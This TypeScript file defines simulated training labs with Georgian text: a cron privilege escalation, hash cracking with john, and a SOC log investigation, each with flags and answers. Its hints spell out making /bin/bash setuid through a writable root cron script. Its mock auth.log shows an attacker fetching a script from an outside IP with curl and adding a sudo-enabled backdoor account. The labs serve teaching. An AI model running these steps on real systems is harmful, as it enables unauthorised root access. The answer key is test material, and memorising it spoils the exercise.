import type { Lab } from "./types";

export const labMtkvari: Lab = {
  id: "mtkvari",
  title: "Mtkvari",
  difficulty: "საშუალო",
  kind: "Linux Privesc · Cron",
  ip: "10.10.11.77",
  story:
    "თქვენ უკვე გაქვთ SSH წვდომა როგორც `dev` მომხმარებელი. სერვერზე რაღაც მუშაობს root-ის სახელით და ვიღაცას ცუდად დაუყენებია უფლებები. გახდით root.",
  startCtx: "box",
  prompts: { box: "dev@mtkvari:~$", root: "root@mtkvari:~#" },
  intro:
    "თქვენ შეხვედით 10.10.11.77-ზე როგორც dev.\nმიზანი: user.txt და root.txt.\nჩაწერეთ `help` ან `hint`.",
  helpText:
    "ენუმერაციის იდეები:\n  id, sudo -l, ls -la, cat /etc/crontab\n  find / -perm -4000 -type f 2>/dev/null\n  ls -l /opt/...\nროცა გეგმა გაქვს — დაამატე ბრძანება სკრიპტში (echo '...' >> სკრიპტი)",
  tasks: [
    { id: "cron", q: "რომელ სკრიპტს უშვებს cron root-ის სახელით?", answer: ["/opt/backup.sh", "backup.sh"], hint: "cat /etc/crontab", xp: 10 },
    { id: "perm", q: "რა უფლებებია ამ სკრიპტზე? (მაგ. rwxrwxrwx ან რიცხვით)", answer: ["rwxrwxrwx", "777"], hint: "ls -l /opt/backup.sh", xp: 15 },
    { id: "user", q: "user.txt flag?", answer: ["geo{always_check_home_first}"], hint: "cat user.txt", xp: 15 },
    { id: "root", q: "root.txt flag?", answer: ["geo{cron_runs_what_you_can_write}"], hint: "სკრიპტს მიამატე: chmod u+s /bin/bash, დაელოდე cron-ს (sleep 60), შემდეგ bash -p", xp: 40 },
  ],
  rules: [
    { ctx: ["box"], re: /^id$/, out: "uid=1000(dev) gid=1000(dev) groups=1000(dev)" },
    { ctx: ["box"], re: /^whoami$/, out: "dev" },
    { ctx: ["box"], re: /^pwd$/, out: "/home/dev" },
    { ctx: ["box"], re: /^uname\s+-a$/, out: "Linux mtkvari 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux" },
    { ctx: ["box"], re: /^ls$/, out: "user.txt" },
    { ctx: ["box"], re: /^ls\s+-la$/, out: `total 28
drwxr-xr-x 3 dev  dev  4096 Nov 12 09:00 .
drwxr-xr-x 4 root root 4096 Nov 10 11:30 ..
-rw------- 1 dev  dev    42 Nov 12 09:01 .bash_history
-rw-r--r-- 1 dev  dev   220 Nov 10 11:30 .bash_logout
-rw-r--r-- 1 dev  dev  3771 Nov 10 11:30 .bashrc
-rw-r--r-- 1 dev  dev    32 Nov 12 09:00 user.txt` },
    { ctx: ["box"], re: /^cat\s+(~\/|\/home\/dev\/)?user\.txt$/, out: "GEO{always_check_home_first}" },
    { ctx: ["box"], re: /^sudo\s+-l$/, out: "Sorry, user dev may not run sudo on mtkvari." },
    { ctx: ["box"], re: /^cat\s+\/etc\/crontab$/, out: `# /etc/crontab: system-wide crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
*/1 *   * * *   root    /opt/backup.sh` },
    { ctx: ["box"], re: /^ls\s+-l\s+\/opt\/backup\.sh$/, out: "-rwxrwxrwx 1 root root 94 Nov 12 09:20 /opt/backup.sh" },
    { ctx: ["box"], re: /^ls\s+-l[a]?\s+\/opt\/?$/, out: `total 4
-rwxrwxrwx 1 root root 94 Nov 12 09:20 backup.sh` },
    { ctx: ["box"], re: /^cat\s+\/opt\/backup\.sh$/, out: `#!/bin/bash
# nightly backup
tar -czf /var/backups/www.tar.gz /var/www/html 2>/dev/null` },
    { ctx: ["box"], re: /^find\s+\/\s+-perm\s+-(4000|u=s).*/, out: `/usr/bin/passwd
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/mount
/usr/bin/sudo
/usr/bin/chfn
(უჩვეულო SUID ფაილი არ ჩანს; სცადეთ cron)` },
    {
      ctx: ["box"],
      re: /^echo\s+.*chmod\s+(u\+s|\+s|4755)\s+\/bin\/bash.*>>\s*\/opt\/backup\.sh$/,
      out: "",
      set: ["planted"],
    },
    { ctx: ["box"], re: /^echo\s+.*>>?\s*\/opt\/backup\.sh$/, out: "" },
    { ctx: ["box"], re: /^sleep\s+\d+$/, need: ["planted"], out: "(cron-მა გაუშვა /opt/backup.sh root-ის სახელით)", set: ["waited"] },
    { ctx: ["box"], re: /^sleep\s+\d+$/, out: "" },
    { ctx: ["box"], re: /^ls\s+-l\s+\/bin\/bash$/, need: ["waited"], out: "-rwsr-xr-x 1 root root 1396520 Jan  6  2022 /bin/bash" },
    { ctx: ["box"], re: /^ls\s+-l\s+\/bin\/bash$/, out: "-rwxr-xr-x 1 root root 1396520 Jan  6  2022 /bin/bash" },
    { ctx: ["box"], re: /^bash\s+-p$/, need: ["waited"], out: "bash-5.1# ", goto: "root" },
    { ctx: ["box"], re: /^bash\s+-p$/, out: "" },
    { ctx: ["box"], re: /^cat\s+\/root\/root\.txt$/, out: "cat: /root/root.txt: Permission denied" },
    { ctx: ["root"], re: /^whoami$/, out: "root" },
    { ctx: ["root"], re: /^id$/, out: "uid=1000(dev) gid=1000(dev) euid=0(root) groups=1000(dev)" },
    { ctx: ["root"], re: /^cat\s+\/root\/root\.txt$/, out: "GEO{cron_runs_what_you_can_write}" },
    { ctx: ["root"], re: /^ls\s+\/root$/, out: "root.txt" },
    { ctx: ["root"], re: /^exit$/, out: "", goto: "box" },
  ],
};

export const labCiphers: Lab = {
  id: "shifrebi",
  title: "შიფრები",
  difficulty: "მარტივი",
  kind: "Crypto · Forensics · Hashes",
  ip: "~/challenge",
  story:
    "თქვენ გადაგცეს საქაღალდე challenge, სადაც რამდენიმე უცნაური ფაილია: დაკოდირებული ტექსტი, ჰეშები, ფოტო და ბარათი. გაიგეთ, რას მალავენ.",
  startCtx: "local",
  prompts: { local: "kali@kali:~/challenge$" },
  intro: "ფაილები: secret.b64, hashes.txt, note.txt, photo.jpg\nჩაწერეთ `ls`, `help` ან `hint`.",
  helpText:
    "შესაძლებელია:\n  ls, cat, base64 -d, hashid, john, strings, exiftool, tr\n  wordlist: /usr/share/wordlists/rockyou.txt",
  tasks: [
    { id: "b64", q: "secret.b64-ში დამალული flag?", answer: ["geo{base64_is_not_encryption}"], hint: "base64 -d secret.b64", xp: 15 },
    { id: "hashtype", q: "რა ტიპის ჰეშებია hashes.txt-ში?", answer: ["md5"], hint: "32 hex სიმბოლო; hashid-ითაც შეგიძლია", xp: 10 },
    { id: "admin", q: "admin-ის პაროლი?", answer: ["password"], hint: "john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt", xp: 20 },
    { id: "nino", q: "nino-ს პაროლი?", answer: ["tbilisi123"], hint: "john --show hashes.txt", xp: 20 },
    { id: "strings", q: "photo.jpg-ში დამალული flag?", answer: ["geo{strings_finds_hidden_text}"], hint: "strings photo.jpg | grep GEO", xp: 20 },
    { id: "rot13", q: "note.txt-ის გაშიფრული flag?", answer: ["geo{rot13_is_not_security}"], hint: "cat note.txt | tr 'A-Za-z' 'N-ZA-Mn-za-m'", xp: 25 },
  ],
  rules: [
    { re: /^ls(\s+-la?)?$/, out: "hashes.txt  note.txt  photo.jpg  secret.b64" },
    { re: /^cat\s+secret\.b64$/, out: "R0VPe2Jhc2U2NF9pc19ub3RfZW5jcnlwdGlvbn0=" },
    { re: /^base64\s+(-d|--decode)\s+secret\.b64$/, out: "GEO{base64_is_not_encryption}" },
    { re: /^cat\s+secret\.b64\s*\|\s*base64\s+(-d|--decode)$/, out: "GEO{base64_is_not_encryption}" },
    { re: /^cat\s+hashes\.txt$/, out: `admin:5f4dcc3b5aa765d61d8327deb882cf99
marko:0d107d09f5bbe40cade3de5c71e9e9b7
nino:ee92b9e15646ac32f6373479a61043bd` },
    { re: /^hashid\b.*/, out: `Analyzing '5f4dcc3b5aa765d61d8327deb882cf99'
[+] MD2
[+] MD5
[+] MD4
[+] Double MD5` },
    {
      re: /^john\b.*--format=raw-md5.*hashes\.txt$/,
      out: `Using default input encoding: UTF-8
Loaded 3 password hashes with no different salts (Raw-MD5 [MD5 256/256 AVX2 8x3])
password         (admin)
letmein          (marko)
tbilisi123       (nino)
3g 0:00:00:01 DONE (2026-11-22 20:50) 2.608g/s
Session completed.`,
      set: ["cracked"],
    },
    { re: /^john\b(?!.*--show).*hashes\.txt$/, out: "Warning: detected hash type \"Raw-MD5\", but the string is also recognized as \"Raw-MD4\"\nUse the \"--format=Raw-MD5\" option to force loading these as that type instead" },
    { re: /^john\s+--show\b.*hashes\.txt$/, need: ["cracked"], out: `admin:password
marko:letmein
nino:tbilisi123

3 password hashes cracked, 0 left` },
    { re: /^john\s+--show\b.*hashes\.txt$/, out: "0 password hashes cracked, 3 left" },
    { re: /^strings\s+photo\.jpg\s*\|\s*grep\s+(-i\s+)?["']?(geo|flag).*$/i, out: "GEO{strings_finds_hidden_text}" },
    { re: /^strings\s+photo\.jpg$/, out: `JFIF
Exif
Canon EOS 80D
...
(ბევრი ხაზი)
GEO{strings_finds_hidden_text}
...` },
    { re: /^exiftool\s+photo\.jpg$/, out: `File Name        : photo.jpg
Camera Model     : Canon EOS 80D
Image Size       : 1920x1080
Comment          : nothing to see here (სცადე strings!)` },
    { re: /^cat\s+photo\.jpg$/, out: "(ბინარული ფაილი — გამოიყენე strings ან exiftool)" },
    { re: /^cat\s+note\.txt$/, out: "zrrg zr ng gur byq oevqtr, synt vf TRB{ebg13_vf_abg_frphevgl}" },
    {
      re: /^(cat\s+note\.txt|echo\s+.+)\s*\|\s*tr\s+["']?(A-Za-z|a-zA-Z)["']?\s+["']?(N-ZA-Mn-za-m|n-za-mN-ZA-M)["']?$/,
      out: "meet me at the old bridge, flag is GEO{rot13_is_not_security}",
    },
  ],
};

export const labLogs: Lab = {
  id: "logs",
  title: "ლოგების დეტექტივი",
  difficulty: "საშუალო",
  kind: "Blue Team · Log Analysis",
  ip: "srv-prod-01",
  story:
    "თქვენ SOC ანალიტიკოსი ხართ. დილით ალერტი მოვიდა: srv-prod-01 ღამით საეჭვოდ იქცეოდა. გაანალიზეთ auth.log და გაარკვიეთ, რა მოხდა.",
  startCtx: "local",
  prompts: { local: "analyst@srv-prod-01:/var/log$" },
  intro: "ფაილი: auth.log (5236 ხაზი)\nიდეა: grep, awk, sort, uniq, wc.\nჩაწერეთ `help` ან `hint`.",
  helpText:
    "სცადეთ:\n  head auth.log\n  grep \"Failed password\" auth.log | wc -l\n  grep \"Failed password\" auth.log | awk '{print $11}' | sort | uniq -c | sort -rn | head\n  grep \"Accepted\" auth.log\n  grep -iE \"sudo|useradd\" auth.log",
  tasks: [
    { id: "count", q: "რამდენი წარუმატებელი პაროლით შესვლის მცდელობაა ლოგში?", answer: ["4821"], hint: "grep \"Failed password\" auth.log | wc -l", xp: 10 },
    { id: "ip", q: "რომელია ყველაზე აქტიური თავდამსხმელის IP?", answer: ["185.220.101.4"], hint: "awk '{print $11}' | sort | uniq -c | sort -rn | head", xp: 20 },
    { id: "acct", q: "რომელი ანგარიში გატეხა თავდამსხმელმა?", answer: ["admin"], hint: "grep \"Accepted\" auth.log — რომელი Accepted password მოდის გარედან?", xp: 20 },
    { id: "time", q: "რომელ დროს მოხდა წარმატებული შესვლა თავდამსხმელის IP-დან? (სს:წთ:წმ)", answer: ["03:21:55"], hint: "იხილე Accepted password ხაზი.", xp: 15 },
    { id: "backdoor", q: "რა სახელის ახალი მომხმარებელი შექმნა თავდამსხმელმა (backdoor)?", answer: ["backdoor"], hint: "grep -iE \"sudo|useradd\" auth.log", xp: 20 },
    { id: "attack", q: "რა ტიპის შეტევით შეაღწია? (ორი სიტყვა ინგლისურად)", answer: ["brute force", "bruteforce", "brute-force"], hint: "ათასობით წარუმატებელი, ბოლოს ერთი წარმატებული.", xp: 15 },
  ],
  rules: [
    { re: /^ls(\s+-la?)?$/, out: "auth.log  syslog  apache2/  dpkg.log" },
    { re: /^wc\s+-l\s+auth\.log$/, out: "5236 auth.log" },
    { re: /^(head|head\s+-n?\s*\d*)\s+auth\.log$|^head\s+-n\s*\d+\s+auth\.log$|^head\s+-\d+\s+auth\.log$/, out: `Nov 19 09:02:11 srv-prod-01 sshd[455]: Accepted publickey for devops from 10.0.4.22 port 50411 ssh2
Nov 19 09:02:11 srv-prod-01 sshd[455]: pam_unix(sshd:session): session opened for user devops
Nov 20 03:14:07 srv-prod-01 sshd[991]: Failed password for root from 185.220.101.4 port 40112 ssh2
Nov 20 03:14:08 srv-prod-01 sshd[991]: Failed password for root from 185.220.101.4 port 40114 ssh2
Nov 20 03:14:08 srv-prod-01 sshd[993]: Failed password for admin from 185.220.101.4 port 40120 ssh2` },
    { re: /^cat\s+auth\.log$/, out: "(5236 ხაზი — გამოიყენეთ head, tail, grep)\nNov 19 09:02:11 srv-prod-01 sshd[455]: Accepted publickey for devops from 10.0.4.22 ...\nNov 20 03:14:07 srv-prod-01 sshd[991]: Failed password for root from 185.220.101.4 ...\n..." },
    { re: /^(grep\s+-c\s+["']?Failed( password)?["']?\s+auth\.log|grep\s+["']?Failed( password)?["']?\s+auth\.log\s*\|\s*wc\s+-l)$/i, out: "4821" },
    {
      re: /^grep\s+["']?Failed( password)?["']?\s+auth\.log\s*\|\s*awk\s+["']\{print\s+\$11\}["']\s*\|\s*sort\s*\|\s*uniq\s+-c\s*\|\s*sort\s+-(rn|nr)(\s*\|\s*head(\s+-(n\s*)?\d+)?)?$/i,
      out: `   4790 185.220.101.4
     19 91.214.124.7
     12 10.0.4.22`,
    },
    {
      re: /^grep\s+["']?Failed( password)?["']?\s+auth\.log\s*\|\s*awk\s+["']\{print\s+\$9\}["']\s*\|\s*sort\s*\|\s*uniq\s+-c\s*\|\s*sort\s+-(rn|nr)(\s*\|\s*head(\s+-(n\s*)?\d+)?)?$/i,
      out: `   3100 root
   1200 admin
    300 test
    221 ubuntu`,
    },
    { re: /^grep\s+["']?Failed( password)?["']?\s+auth\.log$/i, out: `Nov 20 03:14:07 srv-prod-01 sshd[991]: Failed password for root from 185.220.101.4 port 40112 ssh2
Nov 20 03:14:08 srv-prod-01 sshd[991]: Failed password for root from 185.220.101.4 port 40114 ssh2
... (4821 ხაზი, გამოიყენეთ | wc -l ან | awk)` },
    { re: /^grep\s+["']?Accepted["']?\s+auth\.log$/i, out: `Nov 19 09:02:11 srv-prod-01 sshd[455]: Accepted publickey for devops from 10.0.4.22 port 50411 ssh2
Nov 20 03:21:55 srv-prod-01 sshd[1204]: Accepted password for admin from 185.220.101.4 port 51320 ssh2
Nov 20 09:11:03 srv-prod-01 sshd[1711]: Accepted publickey for devops from 10.0.4.22 port 50977 ssh2` },
    { re: /^grep\s+["']?185\.220\.101\.4["']?\s+auth\.log\s*\|\s*grep\s+-v\s+["']?Failed["']?$/, out: `Nov 20 03:21:55 srv-prod-01 sshd[1204]: Accepted password for admin from 185.220.101.4 port 51320 ssh2
Nov 20 03:23:30 srv-prod-01 sshd[1204]: Received disconnect from 185.220.101.4 port 51320:11: disconnected by user` },
    {
      re: /^grep\s+(-i[E]?\s+|-E\s+)["']?(sudo\|useradd|useradd\|sudo|sudo|useradd)["']?\s+auth\.log$/i,
      out: `Nov 20 03:22:40 srv-prod-01 sudo:    admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/bin/curl http://185.220.101.4/x.sh -o /tmp/x.sh
Nov 20 03:22:51 srv-prod-01 sudo:    admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash backdoor
Nov 20 03:22:58 srv-prod-01 useradd[1260]: new user: name=backdoor, UID=1002, GID=1002, home=/home/backdoor, shell=/bin/bash
Nov 20 03:23:12 srv-prod-01 sudo:    admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/sbin/usermod -aG sudo backdoor`,
    },
    { re: /^tail\b.*auth\.log$/, out: `Nov 20 09:10:44 srv-prod-01 CRON[2019]: pam_unix(cron:session): session opened for user root
Nov 20 09:10:44 srv-prod-01 CRON[2019]: pam_unix(cron:session): session closed for user root
Nov 20 09:11:03 srv-prod-01 sshd[1711]: Accepted publickey for devops from 10.0.4.22 port 50977 ssh2` },
  ],
};
